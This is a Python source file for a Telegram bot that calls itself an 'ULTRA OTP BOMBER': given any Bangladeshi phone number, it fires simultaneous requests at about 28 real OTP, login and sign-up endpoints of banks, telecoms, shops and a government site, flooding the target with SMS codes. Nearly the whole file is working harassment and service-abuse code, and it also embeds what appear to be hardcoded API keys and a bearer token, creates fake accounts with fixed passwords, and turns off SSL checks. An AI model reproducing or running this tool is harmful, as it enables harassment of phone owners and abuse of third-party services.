# language: Python 3.10+, file: bot.py
import os, re, asyncio, logging, time
from typing import Optional
import aiohttp
from fastapi import FastAPI, Request, Response
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, CallbackQueryHandler, filters, ContextTypes

# ============================================================
#  LOGGING & ENV
# ============================================================
logging.basicConfig(format="%(asctime)s - %(name)s - %(levelname)s - %(message)s", level=logging.INFO)
logger = logging.getLogger(__name__)

BOT_TOKEN = os.getenv("BOT_TOKEN", "")
WEBHOOK_URL = os.getenv("WEBHOOK_URL", "")

if not BOT_TOKEN:
    raise ValueError("BOT_TOKEN env var is required")

# ============================================================
#  PHONE FORMATTER
# ============================================================
def normalize_phone(raw: str) -> Optional[str]:
    digits = re.sub(r"\D", "", raw)
    if digits.startswith("880") and len(digits) == 13: digits = "0" + digits[3:]
    elif digits.startswith("88") and len(digits) == 12: digits = "0" + digits[2:]
    elif len(digits) == 10 and digits.startswith("1"): digits = "0" + digits
    if re.fullmatch(r"01[3-9]\d{8}", digits): return digits
    return None

def phone_variants(p: str) -> dict:
    m10 = p[1:]
    return {"0": p, "10": m10, "13": "880" + m10, "12": "88" + m10, "plus": "+880" + m10}

# ============================================================
#  ENDPOINTS (Verified Direct APIs)
# ============================================================
def _h_json(): return {"Content-Type": "application/json", "User-Agent": "okhttp/3.9.1"}
def _h_form(): return {"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "okhttp/3.9.1"}
def _h_web(): return {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0 Safari/537.36"}

ENDPOINTS = [
    # ── 1. Core Direct (Working) ──
    {"name": "Fahad Academy BD", "method": "GET", "type": "get", 
     "url": lambda p: f"https://api.fahadacademybd.com/api/get-otp?phone={p['0']}", "headers": _h_web},
    
    {"name": "Training.gov.bd", "method": "POST", "type": "json", 
     "url": lambda p: "https://training.gov.bd/backoffice/api/user/sendOtp", "headers": _h_json, "body": lambda p: {"mobile": p["0"]}},
    
    {"name": "Apex4U", "method": "POST", "type": "json", 
     "url": lambda p: "https://api.apex4u.com/api/auth/login", "headers": _h_json, "body": lambda p: {"phoneNumber": p["0"]}},
    
    {"name": "Oshudpotro", "method": "POST", "type": "json", 
     "url": lambda p: "https://api.osudpotro.com/api/v1/users/send_otp", "headers": _h_json, 
     "body": lambda p: {"os": "web", "mobile": f"+88-{p['0']}", "language": "en", "deviceToken": "web"}},
    
    {"name": "Regal Furniture", "method": "POST", "type": "json", 
     "url": lambda p: "https://regalfurniturebd.com/api/auth/register", "headers": _h_json, 
     "body": lambda p: {"emergency_contact_number": p["0"], "password_confirmation": "Pass@123", "address": "Dhaka", "address_1": "Dhaka", "address_2": "BD", "telephone": p["0"], "agree": True, "device_name": "web_browser", "password": "Pass@123", "district": "Outside Dhaka", "post_code": "200", "name": "User", "company": "dhaka", "email": f"u{p['10'][-6:]}@gmail.com"}},
    
    {"name": "Shikho", "method": "POST", "type": "json", 
     "url": lambda p: "https://api.shikho.com/public/activity/otp", "headers": _h_json, 
     "body": lambda p: {"phone": p["0"], "intent": "ap-discount-request"}},
    
    {"name": "Fundesh (auth)", "method": "POST", "type": "json", 
     "url": lambda p: "https://fundesh.com.bd/api/auth/generateOTP?service_key=", "headers": _h_json, 
     "body": lambda p: {"msisdn": p["10"]}},
    
    {"name": "QuizGiri", "method": "POST", "type": "json", 
     "url": lambda p: f"https://developer.quizgiri.xyz/api/v2.0/send-otp?phone={p['0']}&country_code=+880&fcm_token=null", "headers": _h_json, "body": lambda p: {}},
    
    {"name": "Shudokko", "method": "GET", "type": "get", 
     "url": lambda p: f"http://lpin.dev.mpower-social.com:6001/usermodule/otp_mobile/?mobile_no={p['0']}&email=test%40gmail.com&verification_type=registration", "headers": _h_json},
    
    {"name": "Dhaka Bank", "method": "POST", "type": "json", 
     "url": lambda p: "https://ezybank.dhakabank.com.bd/VerifIDExt2/api/CustOnBoarding/VerifyMobileNumber", "headers": _h_json, 
     "body": lambda p: {"AccessToken": "", "TrackingNo": "", "mobileNo": p["0"], "otpSms": "", "product_id": "250", "requestChannel": "MOB", "trackingStatus": 5}},
    
    {"name": "IQRA", "method": "GET", "type": "get", 
     "url": lambda p: f"http://apibeta.iqra-live.com/api/v2/sent-otp/{p['0']}", "headers": lambda: {"x-user-channel": "apps"}},
    
    {"name": "Daktarbhai", "method": "POST", "type": "json", 
     "url": lambda p: f"https://api.daktarbhai.com/api/v2/otp/generate?=&api_key=BUFWICFGGNILMSLIYUVH&api_secret=WZENOMMJPOKHYOMJSPOGZNAGMPAEZDMLNVXGMTVE&mobile=%2B88{p['0']}&platform=app&activity=login", "headers": _h_json, "body": lambda p: {}},
    
    {"name": "Addabaji (Robi)", "method": "POST", "type": "form", 
     "url": lambda p: "https://addabaji.mobi/twocups-v1-robi/otp.php", "headers": _h_form, "body": lambda p: {"msisdn": p["0"]}},
    
    {"name": "MyGP Cinematic", "method": "POST", "type": "json", 
     "url": lambda p: f"https://api.mygp.cinematic.mobi/api/v1/send-common-otp/88{p['0']}", 
     "headers": lambda: {**_h_json(), "Authorization": "Bearer 1pake4mh5ln64h5t26kpvm3iri"}, "body": lambda p: {}},

    # ── 2. BD E-commerce & Services (Newly Added) ──
    {"name": "Shwapno", "method": "GET", "type": "get", 
     "url": lambda p: f"https://www.shwapno.com/WebAPI/CRMActivation/Validate?Channel=W&otpCRMrequired=false&otpeCOMrequired=true&smssndcnt=8&otpBasedLogin=false&LoyaltyProvider=&MobileNO={p['10']}&countryPhoneCode=%2B88", 
     "headers": _h_web},

    {"name": "Bikroy (Login)", "method": "POST", "type": "json", 
     "url": lambda p: "https://api.bikroy.com/api/v1/auth/send-otp", "headers": _h_json, 
     "body": lambda p: {"phone": f"+88{p['0']}", "type": "login"}},

    {"name": "Arogga", "method": "POST", "type": "form", 
     "url": lambda p: "https://api.arogga.com/v1/auth/sms/send?f=mobile&b=Chrome&v=101.0.4951.54&os=Android&osv=6.0", "headers": _h_form, 
     "body": lambda p: {"mobile": f"+88{p['0']}", "fcmToken": "", "referral": ""}},
    
    {"name": "Nesco", "method": "POST", "type": "form", 
     "url": lambda p: "http://nesco.sslwireless.com/api/v1/login", "headers": _h_form, "body": lambda p: {"phone_number": p["0"]}},
    
    {"name": "Bongo", "method": "POST", "type": "json", 
     "url": lambda p: "https://api.bongo-solutions.com/auth/api/login/send-otp", "headers": _h_json, 
     "body": lambda p: {"operator": "all", "msisdn": p["12"]}},
    
    {"name": "Shopoth", "method": "POST", "type": "form", 
     "url": lambda p: "https://api.shopoth.com/shop/api/v1/otps/send", "headers": _h_form, "body": lambda p: {"phone": p["0"]}},
    
    {"name": "Hoichoi", "method": "POST", "type": "form", 
     "url": lambda p: "https://prod-api.viewlift.com/identity/signup?site=hoichoitv", "headers": _h_form, 
     "body": lambda p: {"requestType": "send", "phoneNumber": f"+88{p['0']}", "emailConsent": True, "whatsappConsent": True}},
    
    {"name": "Paperfly", "method": "POST", "type": "json", 
     "url": lambda p: "https://go-app.paperfly.com.bd/merchant/api/react/registration/request_registration.php", "headers": _h_json, 
     "body": lambda p: {"full_name": "Test", "company_name": "Bomber", "email_address": "test@gmail.com", "phone_number": p["0"]}},
    
    {"name": "TheMallBD", "method": "POST", "type": "json", 
     "url": lambda p: "https://themallbd.com/api/auth/otp_login", "headers": _h_json, 
     "body": lambda p: {"phone_number": f"+88{p['0']}"}},
    
    {"name": "KhaoDao", "method": "POST", "type": "json", 
     "url": lambda p: "https://api.eat-z.com/auth/customer/signin", "headers": _h_json, 
     "body": lambda p: {"username": f"+88{p['0']}"}},

    {"name": "Robi FCM", "method": "POST", "type": "json", 
     "url": lambda p: f"https://circle.robi.com.bd/mylife/gateway/register_fcm.php?regId&msisdn={p['12']}", 
     "headers": _h_json, "body": lambda p: {}},

    {"name": "Robi appcall", "method": "POST", "type": "json", 
     "url": lambda p: f"https://circle.robi.com.bd/mylife/appapi/appcall.php?op=getOTC&pin=13001&app_version=79&msisdn={p['12']}", 
     "headers": _h_json, "body": lambda p: {}},

    {"name": "Rabbitholebd", "method": "POST", "type": "form", 
     "url": lambda p: "https://apix.rabbitholebd.com/appv2/login/requestOTP", "headers": _h_form, 
     "body": lambda p: {"mobile": p["0"]}},
    
    {"name": "Binge", "method": "POST", "type": "form", 
     "url": lambda p: "https://ss.binge.buzz/otp/send/login", "headers": _h_form, 
     "body": lambda p: {"phone": p["0"]}},
]
# ============================================================
#  FIRE ENGINE
# ============================================================
async def fire_endpoint(session: aiohttp.ClientSession, ep: dict, pvars: dict) -> dict:
    try:
        url = ep["url"](pvars)
        headers = ep["headers"]()
        method = ep["method"].upper()
        body = ep.get("body", lambda p: None)(pvars)
        etype = ep.get("type", "json")

        kwargs = {"headers": headers, "timeout": aiohttp.ClientTimeout(total=8)}
        if method == "GET":
            async with session.get(url, **kwargs) as resp:
                await resp.text()
                return {"name": ep["name"], "ok": resp.status < 400, "status": resp.status}
        else:
            if etype == "json": kwargs["json"] = body or {}
            else: kwargs["data"] = body or {}
            async with session.request(method, url, **kwargs) as resp:
                await resp.text()
                return {"name": ep["name"], "ok": resp.status < 400, "status": resp.status}
    except Exception:
        return {"name": ep["name"], "ok": False, "status": "ERR"}

async def run_all(phone_raw: str) -> list[dict]:
    p = normalize_phone(phone_raw)
    if not p: raise ValueError("Invalid BD number")
    pv = phone_variants(p)
    connector = aiohttp.TCPConnector(limit=50, ssl=False)
    async with aiohttp.ClientSession(connector=connector) as session:
        tasks = [fire_endpoint(session, ep, pv) for ep in ENDPOINTS]
        results = await asyncio.gather(*tasks)
    return results

# ============================================================
#  TELEGRAM BOT HANDLERS (Clean Ultra UI)
# ============================================================
async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    text = (
        "💣 <b>ULTRA OTP BOMBER</b> 💣\n\n"
        "Welcome to the most advanced bombing interface.\n"
        "Send any Bangladeshi number to begin.\n\n"
        "📱 <i>Example: <code>01712345678</code></i>"
    )
    keyboard = [[InlineKeyboardButton("📊 Total APIs", callback_data="stats"), InlineKeyboardButton("ℹ️ Help", callback_data="help")]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    await update.message.reply_text(text, reply_markup=reply_markup, parse_mode="HTML")

async def handle_phone(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    text = (update.message.text or "").strip()
    p = normalize_phone(text)
    if not p:
        return await update.message.reply_text("❌ <b>Invalid Number!</b>\nSend 11-digit BD mobile (01XXXXXXXXX).", parse_mode="HTML")
    
    # Initial Bombing UI
    msg = await update.message.reply_text(
        f"⚡ <b>Initializing Payload...</b>\n\n"
        f"📱 <b>Target:</b> <code>{p}</code>\n"
        f"🔄 <b>Status:</b> Firing APIs...",
        parse_mode="HTML"
    )
    await asyncio.sleep(0.5)
    
    try:
        start_time = time.time()
        results = await run_all(p)
        elapsed = round(time.time() - start_time, 2)
    except Exception as e:
        return await msg.edit_text(f"❌ <b>Error:</b> {e}", parse_mode="HTML")

    ok = [r for r in results if r["ok"]]
    fail = [r for r in results if not r["ok"]]
    success_rate = round((len(ok) / len(results)) * 100, 1)

    # Save results to memory for the callback button (if needed later)
    ctx.user_data['last_result'] = {"ok": ok, "fail": fail, "phone": p, "total": len(results)}

    # Final Success UI (Clean Summary Only)
    final_text = (
        f"💥 <b>BOMBING COMPLETE</b> 💥\n"
        f"➖➖➖➖➖➖➖➖➖➖➖➖\n"
        f"📱 <b>Target:</b> <code>{p}</code>\n"
        f"🚀 <b>APIs Fired:</b> {len(results)}\n"
        f"✅ <b>Success:</b> {len(ok)}\n"
        f"❌ <b>Failed:</b> {len(fail)}\n"
        f"📈 <b>Accuracy:</b> {success_rate}%\n"
        f"⏱ <b>Time:</b> {elapsed}s\n"
        f"➖➖➖➖➖➖➖➖➖➖➖➖"
    )
    
    keyboard = [[InlineKeyboardButton("🔄 Bomb Again", callback_data="bomb_again")]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    await msg.edit_text(final_text, reply_markup=reply_markup, parse_mode="HTML")

async def button_handler(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()

    if query.data == "bomb_again":
        await query.edit_message_text("📱 <b>Send the next Bangladeshi number:</b>\n<i>Example: 01712345678</i>", parse_mode="HTML")
    elif query.data == "stats":
        await query.answer(f"🔥 Loaded with {len(ENDPOINTS)} Direct APIs!", show_alert=True)
    elif query.data == "help":
        await query.edit_message_text("💡 <b>How to use:</b>\nSend a number, and the bot will auto-format (+880/880) and fire all APIs.", parse_mode="HTML")

# ============================================================
#  FASTAPI APP
# ============================================================
app = FastAPI()
application = Application.builder().token(BOT_TOKEN).build()
application.add_handler(CommandHandler("start", cmd_start))
application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_phone))
application.add_handler(CallbackQueryHandler(button_handler))

@app.on_event("startup")
async def on_startup():
    await application.initialize()
    if WEBHOOK_URL:
        await application.bot.set_webhook(f"{WEBHOOK_URL}/webhook/{BOT_TOKEN}")
    await application.start()

@app.on_event("shutdown")
async def on_shutdown():
    await application.stop()
    await application.shutdown()

@app.post(f"/webhook/{BOT_TOKEN}")
async def webhook(request: Request):
    data = await request.json()
    update = Update.de_json(data, application.bot)
    await application.process_update(update)
    return Response(status_code=200)

@app.get("/")
async def root():
    return {"status": "ultra_bot_running", "endpoints": len(ENDPOINTS)}
